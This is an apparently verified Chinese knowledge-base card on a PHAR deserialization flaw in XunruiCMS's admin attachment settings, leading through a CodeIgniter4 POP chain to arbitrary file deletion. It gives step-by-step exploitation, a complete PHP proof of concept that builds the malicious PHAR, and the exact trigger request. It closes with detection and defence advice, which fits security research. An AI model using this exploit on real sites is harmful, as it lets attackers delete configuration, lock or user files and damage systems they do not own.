---
id: web-php-deserialization-xunruicms-attach-path-is-dir-phar-ci4-file-delete
title: 迅睿CMS 后台附件设置 is_dir 触发 PHAR 反序列化：CodeIgniter4 RedisHandler→MemcachedHandler→FileHandler POP 链任意文件删除
type: scenario
domain: web
path: web/php/deserialization
technique: xunruicms-attach-path-is-dir-phar-ci4-file-delete
tags:
- php
- phar
- deserialization
- pop-chain
- codeigniter
- cms
- arbitrary-file-delete
- file-upload
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1151
  verified_at: '2026-12-13T11:55:49+08:00'
  notes: 已对照原文全文与 8 张图片核对：test_attach_domain 的 is_dir(SYS_ATTACHMENT_PATH) 触发、RedisHandler->MemcachedHandler->FileHandler unlink 链、附件白名单 txt 上传与 phar:// 检测回显（FileHandler::quit 未定义 Fatal 且堆栈含 RedisHandler->__destruct，证明删除已执行）均与截图一致；验证时修正两处：按 CI4 validateKey 实际行为将 path.key.prefix 改为 path.prefix.key（本例 prefix 为空不影响），并将“反射成链”改为“串成链”；PHP8 前 PHAR metadata 自动反序列化的前置说明正确；未填 affected_versions 正确
url: /docs/web/php/deserialization/web-php-deserialization-xunruicms-attach-path-is-dir-phar-ci4-file-delete/
draft: false
kb_aliases:
- 迅睿CMS 任意文件删除
- test_attach_domain phar 触发
- is_dir 触发 phar
- CodeIgniter4 FileHandler unlink 链
- RedisHandler MemcachedHandler delete 链
- 附件上传目录 phar
---

## 一句话结论

迅睿CMS 后台「附件设置」的 `test_attach_domain` 把用户提交的 `data['SYS_ATTACHMENT_PATH']` 直接交给 `is_dir()`，用 `phar://` 指向上传目录里的附件即可触发 PHAR metadata 反序列化；用 CodeIgniter4 的三个内置类串成一条链——`RedisHandler::__destruct()` 调 `$redis->close()`（改指 `Session\Handlers\MemcachedHandler::close`）→ `$memcached->delete($lockKey)`（改指 `Cache\Handlers\FileHandler::delete`）→ `unlink($path.$prefix.$key)`——把 `lockKey` 设为目标文件绝对路径、`path`/`prefix` 置空，即可实现任意文件删除；链尾 `FileHandler::quit()` 不存在会抛 Fatal，但删除已经发生。

## 原理

- **PHAR 触发面**：PHP 8.0 之前，`phar://` 流在 `is_dir`/`file_exists`/`getimagesize` 等文件函数打开时会解析 PHAR manifest 并对 metadata 执行 `unserialize()`。后台附件设置页把所有附件参数放进 `data` POST 提交，代码 `is_dir($data['SYS_ATTACHMENT_PATH'])` 之前只有「是否含 config」等弱检查，路径完全可控，因此可直接传 `phar://uploadfile/<日期>/<附件>.txt/test.txt`。
- **反序列化不执行构造函数**：这条链的第一个尝试（`MemcachedHandler` 属性里 `new Publisher` 触发 `__construct` 里的 `helper(['filesystem'])`，再靠 `Publisher::__destruct → wipeDirectory → delete_files`）必然失败——反序列化只创建空对象并按序列化数据填属性，不执行任何 `new`/构造函数，`delete_files()` 的 helper 没有被加载，报「Call to undefined function」。这决定了寻找 POP 链时应直接看 `__destruct`/`__wakeup` 等魔术方法与可控属性，而不是依赖构造期的 `new` 副作用。
- **POP 链逐环**：
  1. `CodeIgniter\Cache\Handlers\RedisHandler::__destruct()`：`if (isset($this->redis)) { $this->redis->close(); }`，`$redis` 属性可控，改指 `CodeIgniter\Session\Handlers\MemcachedHandler`；
  2. `MemcachedHandler::close()`：`if (isset($this->memcached)) { if (isset($this->lockKey)) { $this->memcached->delete($this->lockKey); } ... }`，`$memcached`、`$lockKey` 可控，改指 `CodeIgniter\Cache\Handlers\FileHandler`，`lockKey` 放入要删除的文件路径；
  3. `FileHandler::delete(string $key)`：`$key = static::validateKey($key, $this->prefix); return is_file($this->path.$key) && unlink($this->path.$key);`——`path`、`prefix` 置空时，`unlink($lockKey)` 直接删除目标文件。
  之后 `close()` 还会调用 `$this->memcached->quit()`，FileHandler 没有该方法，抛出 `Call to undefined method ...FileHandler::quit()` 的 Fatal——但 `delete()`（即 unlink）在此之前已执行，截图堆栈 `#0 RedisHandler->__destruct()` 正说明链已跑通、文件已删。
- **为什么能拿到任意路径**：`FileHandler::delete` 对 `path.$prefix.$key` 做 `is_file` 判断后 `unlink`（`validateKey` 在 prefix 非空时会把它前置拼到 key 前，本例置空），没有目录约束；只要知道服务器上目标文件的绝对路径（Windows 盘符路径或 Linux 绝对路径），就能删除 Web 进程有权限删除的任何文件（如安装锁文件、配置文件、其他用户上传物）。
- **前置**：能进入后台「系统 → 附件设置」（管理员或被授权的账号），能把 PHAR 文件以附件形式落盘（附件白名单 zip/rar/txt/doc，把 `phar.phar` 改名为 `.txt` 即可），并且 PHP < 8.0（或应用显式反序列化 PHAR）以触发 metadata 反序列化。

## 触发条件

- 目标为迅睿CMS（截图环境为测试站，原文未给出受影响版本区间）。
- 攻击者具备后台「附件设置」权限（管理员或对应授权角色）。
- PHP < 8.0 且未对 `is_dir` 等文件函数的参数做协议/`phar://` 过滤。
- 能把构造好的 PHAR 文件上传到站点可访问的目录（附件上传即可，后缀只需满足白名单）。
- 知道要删除目标文件的服务器绝对路径。

## 利用步骤

1. 本地生成 PHAR：stub 用 `GIF89a` + `<?php __HALT_COMPILER(); ?>`，metadata 为 `RedisHandler{redis: MemcachedHandler{memcached: FileHandler{path:"",prefix:""}, lockKey:"<目标文件绝对路径>"}}`，随便加一个 `test.txt` 条目。
2. 在后台文章发布页用附件上传（或任何可控上传点）把该文件改名为 `.txt` 上传，满足「zip, rar, txt, doc」白名单，拿到 `uploadfile/<日期>/<随机名>.txt` 路径。
3. 打开「系统 → 附件设置」，把「附件上传目录」填为 `phar://uploadfile/<日期>/<随机名>.txt/test.txt`，点击「检测」（即调用 `test_attach_domain`，服务端执行 `is_dir`）。
4. `is_dir` 打开 PHAR → 反序列化 → `unlink` 目标文件；页面返回 JSON 错误与 `Call to undefined method CodeIgniter\Cache\Handlers\FileHandler::quit()` 的 Fatal，但目标文件已被删除。

## PoC

生成 PHAR（本地 PHP，`phar.readonly=Off`；类结构按 CodeIgniter4 命名空间声明）：

```php
<?php
namespace CodeIgniter\Cache\Handlers { class FileHandler { public $path = ''; public $prefix = ''; } }
namespace CodeIgniter\Session\Handlers {
    class MemcachedHandler {
        public $memcached;
        public $lockKey;
        public function __construct($key) { $this->lockKey = $key; $this->memcached = new \CodeIgniter\Cache\Handlers\FileHandler(); }
    }
}
namespace CodeIgniter\Cache\Handlers {
    class RedisHandler {
        public $redis;
        public function __construct($key) { $this->redis = new \CodeIgniter\Session\Handlers\MemcachedHandler($key); }
    }
}
namespace {
    $p = new Phar('phar.phar');
    $p->startBuffering();
    $p->setStub("GIF89a" . "<?php __HALT_COMPILER(); ?>");
    $p->setMetadata(new \CodeIgniter\Cache\Handlers\RedisHandler('D:\\phpstudy_pro\\WWW\\test.test'));
    $p->addFromString('test.txt', 'test');
    $p->stopBuffering();
}
```

触发请求（后台表单等价）：POST `data[SYS_ATTACHMENT_PATH]=phar://uploadfile/202407/<附件>.txt/test.txt&data[SYS_ATTACHMENT_URL]=...` 到 `?c=Api&m=test_attach_domain`。文中截图显示结果：JSON 报「目录无法识别」并伴随 `RedisHandler->__destruct()` 的 Fatal 堆栈，目标文件删除成功。

## 变体与关联

- 同一 CMS 前台还有 `qrcode` 的 `getimagesize` PHAR 触发 + CI4 `BaseModel→Validation` 链到 `system` 的 RCE 卡：`web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system`——同框架同 CMS，但触发函数、POP 链与最终危害都不同（本卡为后台 is_dir + FileHandler unlink 任意删除）。
- 其他 PHAR 任意文件删除链：`web-php-deserialization-phpoffice-xmlwriter-phar-file-delete`（PHPOffice 链）、`web-php-deserialization-phar-file-exists-rmdirr-zip-upload-thinkphp51-rce`（file_exists/rmdirr 触发）。
- 通用原理：任何会打开路径的 PHP 文件函数（`is_dir`/`file_exists`/`filesize`/`getimagesize`/`md5_file` 等）都可作为 PHAR 入口；只要参数可控且未限制协议即可触发反序列化。

## 检测与防御

- 对进入文件函数的用户输入做协议白名单（如仅允许站内相对路径或 http/https），显式拒绝 `phar://` 等包装器；不要只检查是否包含某个目录名。
- 升级 PHP 8.0+（PHAR 打开时不再自动反序列化 metadata），并避免对不可信数据做反序列化。
- 上传文件重命名并重新编码，禁止上传目录内容被 `phar://` 解析；附件目录与后台配置接口做更严格的路径校验（禁止协议前缀、限制在站点目录内）。
- 最小权限：Web 进程只对必要目录有写/删权限，降低任意删除的影响面。
- 检测：后台请求参数中出现 `phar://`；上传附件同时带有 `GIF89a` 头与 `__HALT_COMPILER();` 结构；日志中出现 `FileHandler::quit()` 未定义方法的 Fatal 并伴随 `RedisHandler->__destruct()` 堆栈。
